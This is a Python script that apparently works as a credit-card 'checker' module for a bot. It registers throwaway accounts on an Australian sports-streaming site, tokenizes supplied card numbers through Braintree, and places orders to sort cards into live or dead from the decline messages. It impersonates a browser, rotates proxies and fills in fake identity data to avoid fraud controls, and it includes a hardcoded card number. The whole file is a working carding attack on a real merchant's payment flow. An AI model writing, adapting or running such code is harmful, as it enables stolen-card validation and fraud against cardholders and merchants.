import traceback
from urllib.parse import unquote
import random, asyncio, time, uuid, json, base64, re
from typing import Optional
import requests as req_std
from faker import Faker
from curl_cffi.requests import AsyncSession
from curl_cffi import CurlMime
from bs4 import BeautifulSoup
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

class tools:
    @staticmethod
    def getcard(card: str, fm: int = 1, fy: int = 4) -> dict:
        """
        Parse a card string into components. Accepts several common formats:
        - cc|mm|yyyy|cvv
        - cc|mm|yy|cvv
        - cc|mm/yy|cvv
        - cc|mmyy|cvv

        fm: if 1, month returned without leading zero (or '0' if single 0); otherwise zero-padded.
        fy: if 2, year returned as two digits, else full year (e.g. 2026).
        """
        parts = [p.strip() for p in card.split("|")]
        if len(parts) == 4:
            cc, mm, yy, cvv = parts
        elif len(parts) == 3:
            cc = parts[0]
            mmyy = parts[1]
            cvv = parts[2]
            if "/" in mmyy:
                mm, yy = [x.strip() for x in mmyy.split("/", 1)]
            elif len(mmyy) == 4 and mmyy.isdigit():
                mm, yy = mmyy[:2], mmyy[2:]
            elif len(mmyy) == 2 and mmyy.isdigit():
                # assume month provided and year missing -> treat year as empty
                mm, yy = mmyy, ""
            else:
                raise ValueError("Invalid card date format; expected mm|yy or mm/yy when passing 3 parts")
        else:
            raise ValueError("Invalid card format; expected fields separated by '|' (cc|mm|yy|cvv)")

        # normalize month
        if fm == 1:
            mm = mm.lstrip("0") or "0"
        else:
            mm = mm.zfill(2)

        # normalize year
        if not yy:
            yy = ""
        elif fy == 2:
            yy = yy[-2:]
        else:
            yy = (f"20{yy}" if len(yy) == 2 else yy)

        return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}
    @staticmethod
    def find_between(s: str, first: str, last: str) -> Optional[str]:
        try:
            return s.split(first, 1)[1].split(last, 1)[0]
        except:
            return None
    @staticmethod
    def live(msg: str) -> bool:return msg in ["Charged", "Card Issuer Declined CVV", "Insufficient Funds"]
    @staticmethod
    def userdata() -> dict:
        f = Faker()
        fn, ln = f.first_name(), f.last_name()
        return {"name": f"{fn} {ln}", "first": fn, "last": ln,"address": f.street_address(), "city": f.city(), "state": f.state_abbr(), "zip": f.postcode(),"email": f.email(), "phone": f"2{random.randint(10**8, 10**9-1)}"}

class chk:
    @staticmethod
    async def code(card: str, prox: str = None) -> dict:
        proxy = f"http://{prox}" if prox and "://" not in prox else prox
        res = {"tarjeta": card, "status": False, "message": "Error", "ip": "Unknown"}
        ccd = tools.getcard(card)
        start = time.time()
        for _ in range(5):
            try:
                async with AsyncSession(impersonate="chrome120", proxy=proxy) as session:
                    try: ip = (await session.get("http://httpbin.org/ip", timeout=5)).json()["origin"]
                    except: ip = "Unknown"
                    msg = "No logic implemented"
                    # ########### code start #############
                    user = tools.userdata()
                    email = str(uuid.uuid4())[:8] + "@gmail.com"

                    headers_1 = {
                        'sec-ch-ua-platform': '"Linux"',
                        'Referer': 'https://www.watchafl.com.au/subscribe/',
                        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
                        'sec-ch-ua': '"Not(A:Brand";v="99", "Brave";v="133", "Chromium";v="133"',
                        'Content-Type': 'application/json',
                        'sec-ch-ua-mobile': '?0',
                    }

                    r0 = await session.get('https://www.watchafl.com.au/braintree/client_token', headers=headers_1)
                    
                    bearer = r0.text.split('"token":"')[1].split('"')[0]
                    bearer = base64.b64decode(bearer).decode('utf-8')	
                    bearer = bearer.split('"authorizationFingerprint":"')[1].split('"')[0]
                    
                    headers_2 = {
                        'accept': 'application/json;v=2',
                        'accept-language': 'es-ES,es;q=0.5',
                        'content-type': 'application/json;v=2',
                        'origin': 'https://www.watchafl.com.au',
                        'priority': 'u=1, i',
                        'referer': 'https://www.watchafl.com.au/',
                        'sec-ch-ua': '"Not(A:Brand";v="99", "Brave";v="133", "Chromium";v="133"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'cross-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
                        'x-vimond-tenant': 'foxsport',
                    }

                    json_data = {
                        'userName': email,
                        'firstName': user['first'],
                        'lastName': user['last'],
                        'email': email,
                        'mobileNumber': '',
                        'password': '4568uyrj%^&URTY',
                        'country': 'United States (US)',
                        'receiveEmail': False,
                    }

                    r1 = await session.post('https://vmndapi.foxsports.com.au/api/web/user', headers=headers_2, json=json_data)

                    json_data2 = {
                        'username': email,
                        'password': '4568uyrj%^&URTY',
                        'rememberMe': False,
                    }

                    r2 = await session.post('https://vmndapi.foxsports.com.au/api/authentication/user/login', headers=headers_2, json=json_data2)
                    
                    userid = r2.text.split('"userId" : ')[1].split('}')[0].strip()

                    headers_3 = {
                        'accept': '*/*',
                        'accept-language': 'es-ES,es;q=0.5',
                        'authorization': f'Bearer {bearer}',
                        'braintree-version': '2018-05-10',
                        'origin': 'https://assets.braintreegateway.com',
                        'priority': 'u=1, i',
                        'referer': 'https://assets.braintreegateway.com/',
                        'sec-ch-ua': '"Not(A:Brand";v="99", "Brave";v="133", "Chromium";v="133"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'cross-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
                    }

                    session_id = str(uuid.uuid4()).replace("-", "")

                    json_data3 = {
                        'clientSdkMetadata': {
                            'source': 'client',
                            'integration': 'custom',
                            'sessionId': session_id,
                        },
                        'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId       }     }   } }',
                        'variables': {
                            'input': {
                                'creditCard': {
                                    'number': ccd['cc'],
                                    'expirationMonth': ccd['mm'],
                                    'expirationYear': ccd['yy'],
                                    'cvv': ccd['cvv'],
                                },
                                'options': {
                                    'validate': False,
                                },
                            },
                        },
                        'operationName': 'TokenizeCreditCard',
                    }

                    r3 = await session.post('https://payments.braintree-api.com/graphql', headers=headers_3, json=json_data3)
                    
                    tokenb3 = r3.text.split('"token":"')[1].split('"')[0]

                    headers_4 = {
                        'accept': 'application/json;',
                        'accept-language': 'es-ES,es;q=0.5',
                        'authorization': 'Bearer 9afb5dae-319f-4b20-a01b-be60caabd3d5',
                        'content-type': 'application/json;',
                        'origin': 'https://www.watchafl.com.au',
                        'priority': 'u=1, i',
                        'referer': 'https://www.watchafl.com.au/',
                        'sec-ch-ua': '"Not(A:Brand";v="99", "Brave";v="133", "Chromium";v="133"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'cross-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
                        'x-vimond-tenant': 'foxsport',
                    }

                    json_data4 = {
                        'order': {
                            'userId': int(userid),
                            'productPaymentId': 633,
                            'referrer': 'foxSports',
                            'payment': {
                                'deviceData': '{"device_session_id":"3e2e96208ccd95ec442371676391ce4e","fraud_merchant_id":null,"correlation_id":"c273278d-8c1c-4b41-92db-d9776c5a"}',
                                'nonce': tokenb3,
                                'paymentType': 'CC',
                                'paymentMethod': 'BRAINTREE',
                            },
                        },
                    }

                    r4 = await session.post('https://vmndapi.foxsports.com.au/api/web/order', headers=headers_4, json=json_data4)
                    
                    ide = r4.text.split('"id":')[1].split(',')[0]
                    ipe = r4.text.split('"ip":"')[1].split('"')[0]

                    json_data5 = {
                        'order': {
                            'id': int(ide),
                            'userId': int(userid),
                            'productPaymentId': 633,
                            'referrer': 'foxSports',
                            'payment': {
                                'endUserIp': ipe,
                                'deviceData': '{"device_session_id":"3e2e96208ccd95ec442371676391ce4e","fraud_merchant_id":null,"correlation_id":"c273278d-8c1c-4b41-92db-d9776c5a"}',
                                'nonce': tokenb3,
                                'paymentType': 'CC',
                                'paymentMethod': 'BRAINTREE',
                            },
                        },
                    }

                    r5 = await session.put('https://vmndapi.foxsports.com.au/api/web/order', headers=headers_4, json=json_data5)
                    r5_text = r5.text

                    if 'errors' not in r5_text or 'PAYMENT_ERROR' not in r5_text:
                        res2 = 'Approved ✅'
                        mensaje = '1000 - Approved'
                    else:
                        mensaje = r5_text.split('message : ')[1].split(',')[0]

                        if 'Card Issuer Declined' in mensaje:
                            res2 = 'Approved ✅'
                        elif 'Insufficient Funds' in mensaje:
                            res2 = 'Approved ✅'
                        elif 'cvv' in mensaje:
                            res2 = 'Approved ✅'
                        elif 'avs' in mensaje:
                            res2 = 'Approved ✅'    
                        else:
                            res2 = 'Declined ❌'

                    # ########### code end #############
                    res.update({"message": mensaje, "status": res2, "time": round(time.time() - start, 2), "ip": ip})
                    return res
            except Exception:continue
        return res

async def process(entry: str, proxy: str = None) -> dict:
    """
    Async wrapper to match the interface expected by `bot.py`.

    `bot.py` expects async modules to expose an awaitable `process(entry)`
    that returns a dict with the result. This function delegates to
    `chk.code` which implements the actual logic.
    """
    return await chk.code(entry, proxy)


if __name__ == "__main__":
    print(asyncio.run(chk.code("4833160279630237|12|2028|269",None)))

#if __name__ == "__main__":
#    proxy = input("Proxy: ")
#    while True:
#        card = input("Enter Card: ")
#        print(asyncio.run(chk.code(card, proxy)))